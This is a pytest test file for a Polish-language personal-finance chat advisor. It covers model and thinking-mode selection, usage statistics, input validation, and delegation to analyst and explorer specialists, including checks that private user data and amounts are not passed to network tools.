    for call in adv["llm_calls"]:
        raw = json.dumps(call["request"], ensure_ascii=False)
        assert user.email not in raw and "example.com" not in raw
        assert token and token not in raw
        assert not {k for k in _keys(call["request"]) if k == "id" or k.endswith("_id")}
    # tool results seen by the model
    for call in adv["llm_calls"][1:]:
        tool_msgs = [m for m in call["request"]["messages"] if m["role"] == "tool"]
        for m in tool_msgs:
            payload = json.loads(m["content"])
            assert not {k for k in _keys(payload) if k == "id" or k.endswith("_id")}


# --- Requirement: Thinking toggle / Model choice ---


def test_thinking_on_streams_and_stores_reasoning(auth_client, llm) -> None:
    llm.turns = [
        [
            Chunk(thinking="Myślę"),
            Chunk(thinking=" głośno"),
            Chunk(text="Odpowiedź"),
            Chunk(final=Final()),
        ]
    ]
    code, events, _ = send(auth_client, "Pytanie", thinking=True)
    assert code == 200
    assert llm.requests[0].think is True
    assert "".join(d["delta"] for e, d in events if e == "thinking") == "Myślę głośno"
    cid = chat_id_of(events)
    detail = auth_client.get(f"/api/advisor/chats/{cid}").json()
    assert detail["thinking"] is True
    assert detail["messages"][1]["thinking"] == "Myślę głośno"
    assert detail["messages"][1]["content"] == "Odpowiedź"


def test_thinking_off_is_the_default_and_asks_the_model_not_to_think(auth_client, llm) -> None:
    llm.turns = [text_turn("Odpowiedź")]
    events = send(auth_client, "Pytanie")[1]
    assert llm.requests[0].think is False
    assert "thinking" not in kinds(events)
    cid = chat_id_of(events)
    detail = auth_client.get(f"/api/advisor/chats/{cid}").json()
    assert detail["thinking"] is False and not detail["messages"][1]["thinking"]


def test_model_without_thinking_support_gets_no_think_flag(auth_client, llm) -> None:
    llm._models = [ModelInfo("plain:7b", False)]
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "x", thinking=True)[0] == 200
    assert llm.requests[0].think is None


def test_leaked_think_tags_are_moved_to_thinking_by_the_client(monkeypatch) -> None:
    lines = [
        {"message": {"content": "<think>rozwa"}},
        {"message": {"content": "żam</think>Wynik"}},
        {
            "message": {"content": ""},
            "done": True,
            "prompt_eval_count": 7,
            "eval_count": 3,
            "total_duration": 2_000_000,
            "load_duration": 1_000_000,
            "eval_duration": 1_000_000,
        },
    ]
    _mock_ollama(monkeypatch, chat_lines=lines)
    client = OllamaLLM("http://ollama.test", 5)
    chunks = list(client.chat(llm_module.ChatRequest("m", [], [], None, 1024)))
    assert "".join(c.thinking for c in chunks) == "rozważam"
    assert "".join(c.text for c in chunks) == "Wynik"
    final = chunks[-1].final
    assert final and (final.stats.prompt_tokens, final.stats.completion_tokens) == (7, 3)


def _mock_ollama(monkeypatch, tags=None, shows=None, chat_lines=None):
    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/api/tags":
            return httpx.Response(200, json={"models": [{"name": n} for n in (tags or [])]})
        if request.url.path == "/api/show":
            name = json.loads(request.content)["model"]
            return httpx.Response(200, json={"capabilities": (shows or {})[name]})
        if request.url.path == "/api/chat":
            body = "\n".join(json.dumps(x) for x in chat_lines or [])
            return httpx.Response(200, content=body)
        return httpx.Response(404)

    real = httpx.Client
    monkeypatch.setattr(
        llm_module.httpx,
        "Client",
        lambda **kw: real(transport=httpx.MockTransport(handler), **kw),
    )


def test_model_without_tool_support_is_not_offered(monkeypatch) -> None:
    _mock_ollama(
        monkeypatch,
        tags=["qwen3:8b", "gemma3:4b", "qwen3.5:9b"],
        shows={
            "qwen3:8b": ["completion", "tools", "thinking"],
            "gemma3:4b": ["completion"],
            "qwen3.5:9b": ["completion", "tools"],
        },
    )
    models = OllamaLLM("http://ollama.test", 5).models()
    assert [(m.name, m.thinking) for m in models] == [("qwen3:8b", True), ("qwen3.5:9b", False)]


def test_status_lists_models_and_default(auth_client, llm) -> None:
    body = auth_client.get("/api/advisor/status").json()
    assert body["available"] is True
    assert [m["name"] for m in body["models"]] == ["qwen3:8b", "qwen3.5:9b"]
    assert body["models"][0]["thinking"] is True
    assert body["default_model"] == "qwen3:8b"


def test_status_when_ollama_not_running(auth_client, llm) -> None:
    llm.offline = True
    body = auth_client.get("/api/advisor/status").json()
    assert body["available"] is False and body["error"] == OFFLINE and body["models"] == []


def test_status_when_no_tool_capable_model(auth_client, llm) -> None:
    llm._models = []
    body = auth_client.get("/api/advisor/status").json()
    assert body["available"] is False and body["error"] == NO_MODEL


def test_sending_without_ollama_is_503_with_the_offline_text(auth_client, llm, db) -> None:
    llm.offline = True
    code, _, r = send(auth_client, "Cześć")
    assert code == 503 and r.json()["detail"] == OFFLINE
    assert count(db, Chat) == 0


def test_sending_without_tool_capable_model_is_503(auth_client, llm, db) -> None:
    llm._models = []
    code, _, r = send(auth_client, "Cześć")
    assert code == 503 and r.json()["detail"] == NO_MODEL
    assert count(db, Chat) == 0


def test_saved_chats_stay_readable_when_ollama_is_offline(auth_client, llm) -> None:
    llm.turns = [text_turn("odp", stats=Stats(10, 5, 100, 0, 50))]
    cid = chat_id_of(send(auth_client, "pytanie")[1])
    llm.offline = True
    assert auth_client.get(f"/api/advisor/chats/{cid}").status_code == 200
    assert auth_client.get(f"/api/advisor/chats/{cid}/advanced").status_code == 200
    assert auth_client.get("/api/advisor/chats").status_code == 200
    assert auth_client.get("/api/auth/me").status_code == 200  # other pages do not need the LLM


def test_new_chat_uses_the_default_model(auth_client, llm) -> None:
    llm.turns = [text_turn("ok")]
    cid = chat_id_of(send(auth_client, "x")[1])
    assert llm.requests[0].model == "qwen3:8b"
    assert auth_client.get(f"/api/advisor/chats/{cid}").json()["model"] == "qwen3:8b"


def test_change_model_mid_chat_is_used_and_listed_in_advanced_view(auth_client, llm) -> None:
    llm.turns = [text_turn("a"), text_turn("b")]
    cid = chat_id_of(send(auth_client, "pierwsze")[1])
    send(auth_client, "drugie", chat_id=cid, model="qwen3.5:9b")
    assert [r.model for r in llm.requests] == ["qwen3:8b", "qwen3.5:9b"]
    assert auth_client.get(f"/api/advisor/chats/{cid}").json()["model"] == "qwen3.5:9b"
    adv = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()
    assert adv["usage"]["models"] == ["qwen3:8b", "qwen3.5:9b"]
    assert [c["model"] for c in adv["llm_calls"]] == ["qwen3:8b", "qwen3.5:9b"]


def test_unknown_model_is_422_and_stores_nothing(auth_client, llm, db) -> None:
    code, _, _ = send(auth_client, "x", model="gemma3:4b")
    assert code == 422 and count(db, Chat) == 0


# --- Requirement: Advanced view ---


def test_stats_after_an_answer_with_tools(auth_client, llm) -> None:
    llm.turns = [
        tool_turn(
            "ask_analyst", {"task": "2+2"}, call_id="d1", stats=Stats(100, 10, 1000, 200, 500)
        ),
        tool_turn("calculate", {"expression": "2+2"}, stats=Stats(60, 5, 500, 100, 250)),
        text_turn("Cztery", stats=Stats(40, 5, 500, 100, 250)),
        text_turn("Cztery.", stats=Stats(150, 20, 2000, 0, 1000)),
    ]
    events = send(auth_client, "Ile to 2+2?")[1]
    assert one(events, "done")["usage"] == {"prompt_tokens": 350, "completion_tokens": 40}
    cid = chat_id_of(events)
    adv = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()
    u = adv["usage"]
    assert u["llm_calls"] == 4
    assert (u["prompt_tokens"], u["completion_tokens"]) == (350, 40)
    assert u["models"] == ["qwen3:8b"]
    assert u["total_ms"] == 4000 and u["eval_ms"] == 2000
    assert Decimal(u["tokens_per_second"]) == Decimal("20.0")
    assert ("calculate", 1, 0) in [(t["name"], t["calls"], t["failures"]) for t in u["tools"]]
    assert len(adv["llm_calls"]) == 4 and len(adv["tool_calls"]) == 2  # delegation + calculate
    assert [(c["prompt_tokens"], c["completion_tokens"]) for c in adv["llm_calls"]] == [
        (100, 10),
        (60, 5),
        (40, 5),
        (150, 20),
    ]


def test_failed_tool_call_counts_as_a_failure_in_stats(auth_client, llm) -> None:
    llm.turns = via("ask_analyst", [tool_turn("calculate", {"expression": "x+1"})],
                    text_turn("ok"))  # fmt: skip
    cid = chat_id_of(send(auth_client, "licz")[1])
    tools = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()["usage"]["tools"]
    assert ("calculate", 1, 1) in [(t["name"], t["calls"], t["failures"]) for t in tools]


def test_raw_request_contains_prompt_snapshot_history_tools_and_options(auth_client, llm) -> None:
    llm.turns = delegate("ask_analyst", "Licz", [text_turn("r", stats=Stats(1, 1, 1, 1, 1))]) + [
        text_turn("a", stats=Stats(1, 1, 1, 1, 1))
    ]
    cid = chat_id_of(send(auth_client, "Pytanie testowe")[1])
    calls = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()["llm_calls"]
    call = calls[0]
    req = call["request"]
    assert req["messages"][0]["role"] == "system" and "Stocky" in req["messages"][0]["content"]
    assert "Dzisiejsza data" in req["messages"][0]["content"]
    assert req["messages"][-1]["content"] == "Pytanie testowe"
    assert {t["function"]["name"] for t in req["tools"]} >= {"ask_analyst", "ask_explorer"}
    assert req["model"] == "qwen3:8b" and req["options"]["num_ctx"] > 0
    assert call["prompt_version"]
    analyst = next(c for c in calls if c["specialist"] == ANALYST)["request"]
    assert {t["function"]["name"] for t in analyst["tools"]} >= {
        "get_month_summary",
        "spending_by_category",
        "search_transactions",
        "get_portfolio",
        "get_profile",
        "get_quote",
        "calculate",
        "savings_plan",
    }


def test_very_long_chat_drops_oldest_turns_but_keeps_prompt_snapshot_and_new_message(
    auth_client, llm
) -> None:
    llm.turns = [text_turn("ok") for _ in range(25)]
    cid = None
    for i in range(25):
        body = f"MSG-{i:02d} " + "dłuższy tekst " * 270  # about 3,800 characters
        code, events, _ = send(auth_client, body[:4000], chat_id=cid)
        assert code == 200
        cid = chat_id_of(events)
    last = llm.requests[-1].messages
    assert last[0]["role"] == "system" and "Dzisiejsza data" in last[0]["content"]
    assert last[-1]["role"] == "user" and last[-1]["content"].startswith("MSG-24")
    sent = json.dumps(last, ensure_ascii=False)
    assert "MSG-00" not in sent and "MSG-23" in sent
    assert len(last) < 2 * 25 + 1
    # the raw view shows what was actually sent
    adv = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()
    stored = json.dumps(adv["llm_calls"][-1]["request"], ensure_ascii=False)
    assert "MSG-00" not in stored and "MSG-24" in stored


def test_advanced_view_of_another_users_chat_is_404(auth_client, other_auth_client, llm) -> None:
    llm.turns = [text_turn("a")]
    cid = chat_id_of(send(auth_client, "x")[1])
    assert other_auth_client.get(f"/api/advisor/chats/{cid}/advanced").status_code == 404


def test_chat_endpoints_expose_no_user_id_or_email(auth_client, llm, user) -> None:
    llm.turns = [text_turn("a")]
    cid = chat_id_of(send(auth_client, "x")[1])
    for path in ("", "/advanced"):
        raw = auth_client.get(f"/api/advisor/chats/{cid}{path}").text
        assert "user_id" not in raw and user.email not in raw


# --- Lifecycle ---


def test_streaming_messages_are_marked_failed_on_startup(
    db: Session, user: User, test_engine
) -> None:
    from sqlalchemy.orm import sessionmaker

    from coffer.advisor import runs

    chat = make_chat(db, user)
    db.add(_message(chat, seq=1))
    db.add(_message(chat, seq=2, role="assistant", content="", status="streaming"))
    db.commit()
    runs.recover(sessionmaker(bind=test_engine))
    db.expire_all()
    statuses = [m.status for m in db.scalars(select(Message).order_by(Message.seq))]
    assert statuses == ["complete", "failed"]


# --- Hardening ---


def test_nul_in_message_or_title_is_422(auth_client, llm, db) -> None:
    assert send(auth_client, "a\x00b")[0] == 422
    assert count(db, Chat) == 0
    llm.turns = [text_turn("ok")]
    cid = chat_id_of(send(auth_client, "Tytuł")[1])
    assert (
        auth_client.patch(f"/api/advisor/chats/{cid}", json={"title": "a\x00b"}).status_code == 422
    )
    assert auth_client.get(f"/api/advisor/chats/{cid}").json()["title"] == "Tytuł"


def test_model_name_over_100_chars_is_422(auth_client, llm, db) -> None:
    assert send(auth_client, "x", model="m" * 101)[0] == 422
    assert count(db, Chat) == 0
    llm.turns = [text_turn("ok")]
    cid = chat_id_of(send(auth_client, "x")[1])
    r = auth_client.patch(f"/api/advisor/chats/{cid}", json={"model": "m" * 101})
    assert r.status_code == 422


def test_patch_with_uninstalled_model_is_422_and_model_unchanged(auth_client, llm) -> None:
    llm.turns = [text_turn("ok")]
    cid = chat_id_of(send(auth_client, "x")[1])
    r = auth_client.patch(f"/api/advisor/chats/{cid}", json={"model": "gemma3:4b"})
    assert r.status_code == 422
    assert "Wybrany model jest niedostępny" in json.dumps(r.json(), ensure_ascii=False)
    assert auth_client.get(f"/api/advisor/chats/{cid}").json()["model"] == "qwen3:8b"
    ok = auth_client.patch(f"/api/advisor/chats/{cid}", json={"model": "qwen3.5:9b"})
    assert ok.status_code == 200 and ok.json()["model"] == "qwen3.5:9b"


def test_no_leaked_run_after_409_and_after_answer_finishes(auth_client, llm) -> None:
    gate = Gate()
    llm.turns = [[gate, Chunk(text="x"), Chunk(final=Final())]]
    t, box = post_in_thread(auth_client, "pierwsze")
    assert gate.reached.wait(10)
    assert send(auth_client, "drugie")[0] == 409
    assert send(auth_client, "trzecie")[0] == 409
    gate.release.set()
    t.join(10)
    assert box["resp"].status_code == 200
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "czwarte")[0] == 200


def test_no_leaked_run_after_a_failed_answer(auth_client, llm) -> None:
    llm.turns = [[LLMError("boom")]]
    send(auth_client, "x")
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "y")[0] == 200


@pytest.mark.parametrize(
    "name,args",
    [
        ("n" * 150, {}),
        ("calculate", {"expression": "1+1\u0000"}),
        ("calculate", '{"expression": "1+1"}'),
        ("calculate", "not json at all"),
        ("calculate", ["a"]),
        ("get_month_summary", {"month": "2026-10\u0000"}),
        ("", {}),
    ],
)
def test_malformed_tool_call_does_not_end_the_answer(auth_client, llm, name, args) -> None:
    llm.turns = [
        [Chunk(final=Final([ToolRequest("c1", name, args)]))],  # type: ignore[arg-type]
        text_turn("Odpowiadam mimo błędu."),
    ]
    code, events, _ = send(auth_client, "x")
    assert code == 200
    done = one(events, "done")
    assert done["status"] == "complete"
    cid = chat_id_of(events)
    msgs = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"]
    assert msgs[1]["content"] == "Odpowiadam mimo błędu."


def test_stop_works_while_the_llm_sends_nothing(auth_client, llm) -> None:
    gate = Gate()
    llm.turns = [[Chunk(text="Częściowa"), gate, Chunk(text=" nigdy"), Chunk(final=Final())]]
    t, box = post_in_thread(auth_client, "pisz")
    assert gate.reached.wait(10)
    cid = auth_client.get("/api/advisor/chats").json()[0]["id"]
    started = time.monotonic()
    assert auth_client.post(f"/api/advisor/chats/{cid}/stop").status_code == 204
    t.join(2.5)
    took = time.monotonic() - started
    stuck = t.is_alive()
    gate.release.set()  # always free the blocked step
    t.join(10)
    assert not stuck and took < 2.5
    events = parse_sse(box["resp"].text)
    assert one(events, "done")["status"] == "stopped"
    msgs = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"]
    assert msgs[1]["status"] == "stopped" and msgs[1]["content"].startswith("Częściowa")
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "dalej", chat_id=cid)[0] == 200


def test_snapshot_and_portfolio_tool_make_no_network_calls_and_write_no_quotes(
    auth_client, llm, db, user, monkeypatch
) -> None:
    import yfinance

    from coffer.market import service as market
    from coffer.market.models import MarketQuote

    def boom(*a, **k):
        raise AssertionError("network or quote-cache access")

    for name in (
        "get_quotes",
        "get_fx_quote",
        "fetch_quotes",
        "store_quotes",
        "_fetch_quote",
        "_fetch_fx_rate",
        "_upsert_quotes",
    ):
        monkeypatch.setattr(market, name, boom)
    monkeypatch.setattr(yfinance, "Ticker", boom)
    market.clear_cache()
    db.add(
        Holding(
            user_id=user.id,
            name="Apple",
            symbol="AAPL",
            asset_class="stock",
            quantity=Decimal("2"),
            purchase_price=Decimal("100.00"),
        )
    )
    db.add(
        Holding(
            user_id=user.id,
            name="Fundusz",
            asset_class="etf",
            quantity=Decimal("1"),
            purchase_price=Decimal("50.00"),
            manual_value=Decimal("60.00"),
        )
    )
    db.commit()
    llm.turns = via("ask_analyst", [tool_turn("get_portfolio", {})], text_turn("ok"))
    code, events, _ = send(auth_client, "Mój portfel")
    assert code == 200
    assert inner_results(events)[0]["status"] == "ok"
    assert one(events, "done")["status"] == "complete"
    assert "Apple" in system_text(llm.requests[0])
    assert count(db, MarketQuote) == 0
    assert market._quote_cache == {} and market._fx_cache == {}


# --- add-advisor-orchestration: coordinator and specialists ---

# Limits of design D6, kept in one place (a spike may revise them).
MAX_DELEGATIONS = 3
SPECIALIST_ROUNDS = 4
ANALYST, EXPLORER = "analyst", "explorer"  # values of the `specialist` field


def delegate(tool: str, task: str, specialist_turns: list, call_id: str = "d1") -> list:
    """Scripted turns: Stocky delegates, then the specialist's own turns run in order."""
    return [tool_turn(tool, {"task": task}, call_id=call_id), *specialist_turns]


def via(tool: str, inner: list, *final, task: str = "Zadanie", call_id: str = "d1") -> list:
    """Delegate to a specialist whose own turns are `inner`, then Stocky's `final` turns."""
    return delegate(tool, task, [*inner, text_turn("Raport.")], call_id) + list(final)


def inner_calls(events) -> list[dict]:
    """tool_call events made by specialists (not the delegations themselves)."""
    return [d for e, d in events if e == "tool_call" and d.get("parent_call_id")]


def inner_results(events) -> list[dict]:
    ids = {d["call_id"] for d in inner_calls(events)}
    return [d for d in tool_results(events) if d["call_id"] in ids]


def delegations(events) -> list[dict]:
    return [d for e, d in events if e == "tool_call" and d["name"].startswith("ask_")]


def nested(events, parent: str) -> list[dict]:
    return [d for e, d in events if e == "tool_call" and d.get("parent_call_id") == parent]


def result_of(events, call_id: str) -> dict:
    found = [d for e, d in events if e == "tool_result" and d["call_id"] == call_id]
    assert len(found) == 1, (call_id, [d["call_id"] for d in tool_results(events)])
    return found[0]


def tool_names(request) -> set[str]:
    return {t["function"]["name"] for t in request.tools}


# --- add-portfolio-insights: portfolio_insights tool ---


def _warm_insights(client, fake, *, with_usd=True, with_etf=True) -> None:
    """Fill the global caches through the page endpoint, then cut the network."""
    fake.prices["AAPL"] = {"lastPrice": 120.0, "previousClose": 120.0, "currency": "USD"}
    fake.prices["USDPLN=X"] = {"lastPrice": 3.5, "currency": "PLN"}
    fake.prices["SPY"] = {"lastPrice": 100.0, "previousClose": 100.0, "currency": "PLN"}
    fake.fx_history["USD"] = {dt.date(2026, 6, 2): "4.00"}
    fake.funds["SPY"] = {"top": [("AAPL", "Apple Inc", 0.06)], "sectors": {}}
    if with_usd:
        r = client.post(
            "/api/portfolio/holdings",
            json={"name": "Apple", "symbol": "AAPL", "asset_class": "stock", "quantity": "10",
                  "purchase_price": "100.00", "currency": "USD",
                  "purchase_date": "2026-06-02"},
        )  # fmt: skip
        assert r.status_code == 201
    if with_etf:
        r = client.post(
            "/api/portfolio/holdings",
            json={"name": "SPDR", "symbol": "SPY", "asset_class": "etf", "quantity": "1",
                  "purchase_price": "100.00"},
        )  # fmt: skip
        assert r.status_code == 201
    assert client.get("/api/portfolio/insights").status_code == 200


def _cut_network(monkeypatch) -> list[str]:
    import yfinance

    from coffer.market import service as market

    market.clear_cache()
    calls: list[str] = []

    def boom(symbol, *a, **k):
        calls.append(symbol)
        raise AssertionError("network access from the portfolio_insights tool")

    monkeypatch.setattr(yfinance, "Ticker", boom)
    return calls


def _tool_message_text(request) -> str:
    return "\n".join(m["content"] for m in request.messages if m["role"] == "tool")


def test_portfolio_insights_dominant_market_question(
    auth_client, llm, fake_yf_data, monkeypatch
) -> None:
    _warm_insights(auth_client, fake_yf_data, with_usd=False)
    calls = _cut_network(monkeypatch)
    llm.turns = delegate("ask_analyst", "Na jakim rynku jest najwięcej?", [
        tool_turn("portfolio_insights", {}, call_id="a1"),
        text_turn("Głównie USA (szacunek)."),
    ]) + [text_turn("Głównie USA (szacunek).")]  # fmt: skip
    code, events, _ = send(auth_client, "Na jakim rynku jestem najbardziej wystawiony?")
    assert code == 200
    assert delegations(events)[0]["name"] == "ask_analyst"
    res = result_of(events, "a1")
    assert res["status"] == "ok"
    payload = json.dumps(res["result"], ensure_ascii=False)
    assert any(s in payload for s in ("Stany", "USA", "United States"))
    assert "szacunek" in payload.lower() or "estimate" in payload.lower()
    assert any(s in _tool_message_text(llm.requests[2]) for s in ("Stany", "USA", "United"))
    assert one(events, "done")["status"] == "complete"
    assert calls == []


def test_portfolio_insights_currency_effect_question(
    auth_client, llm, fake_yf_data, monkeypatch
) -> None:
    _warm_insights(auth_client, fake_yf_data, with_etf=False)
    calls = _cut_network(monkeypatch)
    llm.turns = delegate("ask_analyst", "Efekt kursu dolara", [
        tool_turn("portfolio_insights", {}, call_id="a1"),
        text_turn("Efekt walutowy: -500.00 zł."),
    ]) + [text_turn("Straciłeś 500,00 zł.")]  # fmt: skip
    code, events, _ = send(auth_client, "Ile straciłem na kursie dolara?")
    assert code == 200
    res = result_of(events, "a1")
    assert res["status"] == "ok"
    payload = json.dumps(res["result"], ensure_ascii=False)
    assert "-500.00" in payload and "700.00" in payload  # strings from analytics (N04)
    assert "-500.00" in _tool_message_text(llm.requests[2])
    assert calls == []


def test_portfolio_insights_tool_is_listed_and_labelled(auth_client, llm, fake_yf_data) -> None:
    llm.turns = delegate("ask_analyst", "Analiza", [
        tool_turn("portfolio_insights", {}, call_id="a1"),
        text_turn("raport"),
    ]) + [text_turn("ok")]  # fmt: skip
    events = send(auth_client, "Analiza")[1]
    cid = chat_id_of(events)
    calls = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]["tool_calls"]
    tc = next(c for c in calls if c["name"] == "portfolio_insights")
    assert tc["label"] == "Analizuję portfel" and tc["status"] == "ok"


def test_portfolio_insights_reads_only_the_current_users_data(
    auth_client, other_auth_client, llm, fake_yf_data, monkeypatch
) -> None:
    _warm_insights(other_auth_client, fake_yf_data)
    _cut_network(monkeypatch)
    llm.turns = delegate("ask_analyst", "Analiza portfela", [
        tool_turn("portfolio_insights", {}, call_id="a1"),
        text_turn("raport"),
    ]) + [text_turn("ok")]  # fmt: skip
    res = result_of(send(auth_client, "Analiza portfela")[1], "a1")
    assert res["status"] == "ok"
    payload = json.dumps(res["result"], ensure_ascii=False)
    assert "AAPL" not in payload and "SPY" not in payload and "-500.00" not in payload


# --- add-advisor-orchestration: delegation tests ---

ORCH_SNAPSHOT_AMOUNT = "4321.50"


def _seed_last_month(db, user, category_id, amount="-4321.50") -> None:
    today = dt.date.today()
    last = (today.replace(day=1) - dt.timedelta(days=1)).replace(day=10)
    add_tx(db, user, last, amount, category_id("Jedzenie"))


def test_stocky_is_offered_the_specialists_as_tools(auth_client, llm, knowledge_no_model) -> None:
    llm.turns = [text_turn("ok")]
    send(auth_client, "Cześć")
    # Stocky: the two specialists and his own calculation tools, no other data or network tool
    assert tool_names(llm.requests[0]) == {
        "ask_analyst",
        "ask_explorer",
        "calculate",
        "savings_plan",
    }


def test_savings_plan_without_delegation(auth_client, llm) -> None:
    llm.turns = [
        tool_turn("savings_plan", {"goal": "20000", "months": 24}),
        text_turn("Odkładaj 833.33 zł miesięcznie."),
    ]
    events = send(auth_client, "Ile odkładać, żeby uzbierać 20 000 zł w 2 lata?")[1]
    assert delegations(events) == []
    (call,) = [d for e, d in events if e == "tool_call"]
    assert call["name"] == "savings_plan" and call["source"] == "builtin"
    assert call.get("specialist") is None and call.get("parent_call_id") is None
    res = one(events, "tool_result")
    assert res["status"] == "ok" and res["result"]["monthly_amount"] == "833.33"
    assert len(llm.requests) == 2  # no specialist ran
    cid = chat_id_of(events)
    (tc,) = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]["tool_calls"]
    assert tc["specialist"] is None and tc["parent_call_id"] is None and tc["status"] == "ok"


def test_data_question_is_delegated_to_the_analyst(auth_client, llm, db, user, category_id) -> None:
    seed_spending(db, user, category_id)
    args = {"from_month": "2026-08", "to_month": "2026-10"}
    llm.turns = delegate("ask_analyst", "Wydatki według kategorii sie-paź 2026", [
        tool_turn("spending_by_category", args, call_id="a1"),
        text_turn("Jedzenie: 350.42 zł, razem 390.42 zł."),
    ]) + [text_turn("Najwięcej wydajesz na jedzenie: 350.42 zł.")]  # fmt: skip
    code, events, _ = send(auth_client, "Na co wydaję najwięcej i jak to się zmienia?")
    assert code == 200
    (d,) = delegations(events)
    assert d["name"] == "ask_analyst" and d["source"] == "specialist"
    assert d["args"] == {"task": "Wydatki według kategorii sie-paź 2026"}
    assert "Analityk" in d["label"]
    (inner,) = nested(events, d["call_id"])
    assert inner["name"] == "spending_by_category" and inner["specialist"] == ANALYST
    assert result_of(events, "a1")["status"] == "ok"
    assert result_of(events, d["call_id"])["status"] == "ok"
    # Stocky's last request carries the analyst's report as the tool result
    assert "350.42" in _tool_message_text(llm.requests[3])
    assert one(events, "done")["status"] == "complete"
    cid = chat_id_of(events)
    msg = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]
    assert msg["content"] == "Najwięcej wydajesz na jedzenie: 350.42 zł."


def test_greeting_is_answered_without_delegating(auth_client, llm) -> None:
    llm.turns = [text_turn("Cześć! Pomagam z budżetem i portfelem.")]
    events = send(auth_client, "Cześć, co potrafisz?")[1]
    assert "tool_call" not in kinds(events) and len(llm.requests) == 1
    assert one(events, "done")["status"] == "complete"


def test_market_question_is_delegated_to_the_explorer(mcp_app, llm) -> None:
    client = mcp_app([entry("fakenews", ["news"], network=True)])
    llm.turns = delegate("ask_explorer", "Najnowsze wiadomości o Orlenie (PKN.WA)", [
        tool_turn("fakenews__news", {"symbol": "PKN.WA"}, call_id="e1"),
        text_turn("Dwa artykuły o Orlenie."),
    ]) + [text_turn("Są dwa nowe artykuły o Orlenie.")]  # fmt: skip
    events = send(client, "Co słychać w wiadomościach o Orlenie?")[1]
    (d,) = delegations(events)
    assert d["name"] == "ask_explorer" and "Eksplorator" in d["label"]
    (inner,) = nested(events, d["call_id"])
    assert inner["name"] == "fakenews__news" and inner["specialist"] == EXPLORER
    assert result_of(events, "e1")["status"] == "ok"
    assert one(events, "done")["status"] == "complete"


def test_each_specialist_gets_only_its_prompt_and_the_task(auth_client, llm) -> None:
    task = "Policz 2+2"
    llm.turns = delegate("ask_analyst", task, [text_turn("4")]) + [text_turn("Cztery.")]
    cid = chat_id_of(send(auth_client, "pierwsze pytanie")[1])
    llm.turns = delegate("ask_analyst", task, [text_turn("4")]) + [text_turn("Cztery.")]
    send(auth_client, "drugie pytanie", chat_id=cid)
    req = llm.requests[4]  # the analyst's request in the second answer
    roles = [m["role"] for m in req.messages]
    assert roles == ["system", "user"] and req.messages[1]["content"] == task
    assert "pierwsze pytanie" not in json.dumps(req.messages, ensure_ascii=False)


def test_analyst_has_the_snapshot_and_no_network_tool(mcp_app, llm) -> None:
    client = mcp_app(
        [entry("fakenews", ["news"], network=True), entry("fakeweb", ["search"], network=True)]
    )
    llm.turns = delegate("ask_analyst", "Co z budżetem?", [text_turn("ok")]) + [text_turn("ok")]
    cid = chat_id_of(send(client, "Jak mój budżet?")[1])
    analyst_req = llm.requests[1]
    assert not any("__" in n for n in tool_names(analyst_req))
    assert {"spending_by_category", "get_portfolio", "calculate", "portfolio_insights"} <= (
        tool_names(analyst_req)
    )
    assert "Dzisiejsza data" in system_text(analyst_req)
    raw = client.get(f"/api/advisor/chats/{cid}/advanced").json()["llm_calls"][1]
    assert raw["specialist"] == ANALYST
    assert not any("__" in t["function"]["name"] for t in raw["request"]["tools"])


def test_explorer_gets_no_snapshot_and_no_user_data_tools(
    mcp_app, llm, db, user, category_id
) -> None:
    _seed_last_month(db, user, category_id)
    client = mcp_app(
        [entry("fakenews", ["news"], network=True), entry("fakeweb", ["search"], network=True)]
    )
    llm.turns = delegate("ask_explorer", "Wiadomości o rynku ETF", [text_turn("brak")]) + [
        text_turn("ok")
    ]
    cid = chat_id_of(send(client, "Co z ETF-ami?")[1])
    req = llm.requests[1]
    blob = json.dumps(req.messages, ensure_ascii=False)
    assert "4321" not in blob and "Jedzenie" not in blob and "Dzisiejsza data" not in blob
    assert [m["role"] for m in req.messages] == ["system", "user"]
    names = tool_names(req)
    assert {"fakenews__news", "fakeweb__search"} <= names
    assert not names & {"get_portfolio", "get_profile", "search_transactions", "calculate",
                        "get_month_summary", "spending_by_category", "portfolio_insights",
                        "ask_analyst", "ask_explorer"}  # fmt: skip
    raw = client.get(f"/api/advisor/chats/{cid}/advanced").json()["llm_calls"][1]
    assert raw["specialist"] == EXPLORER
    assert "4321" not in json.dumps(raw["request"], ensure_ascii=False)


def test_amount_in_a_task_for_the_explorer_is_blocked(mcp_app, llm, db, user, category_id) -> None:
    _seed_last_month(db, user, category_id)
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = delegate("ask_explorer", "znajdź ETF za 4321.50 zł", [text_turn("nie powinno")]) + [
        text_turn("Nie mogę tego sprawdzić w internecie.")
    ]
    code, events, _ = send(client, "Co zrobić z oszczędnościami?")
    assert code == 200
    (d,) = delegations(events)
    res = result_of(events, d["call_id"])
    assert res["status"] == "blocked" and res["result"]["reason"]
    assert len(llm.requests) == 2  # the explorer never started
    assert any(m["role"] == "tool" and "blocked" in m["content"] for m in llm.requests[1].messages)
    assert one(events, "done")["status"] == "complete"
    row = stored_calls(db)[0]
    assert row.status == "blocked" and row.source == "specialist"
    assert row.args == {"task": "znajdź ETF za 4321.50 zł"}


def test_amount_found_by_the_analyst_cannot_be_passed_to_the_explorer(
    mcp_app, llm, db, user, category_id
) -> None:
    _seed_last_month(db, user, category_id)
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = [
        tool_turn("ask_analyst", {"task": "Wydatki zeszłego miesiąca"}, call_id="d1"),
        tool_turn("get_month_summary", {}, call_id="a1"),
        text_turn("Wydatki: 4321.50 zł."),
        tool_turn("ask_explorer", {"task": "ETF za 4321.50 zł"}, call_id="d2"),
        text_turn("Dobrze."),
    ]
    events = send(client, "Gdzie zainwestować nadwyżkę?")[1]
    assert result_of(events, "d1")["status"] == "ok"
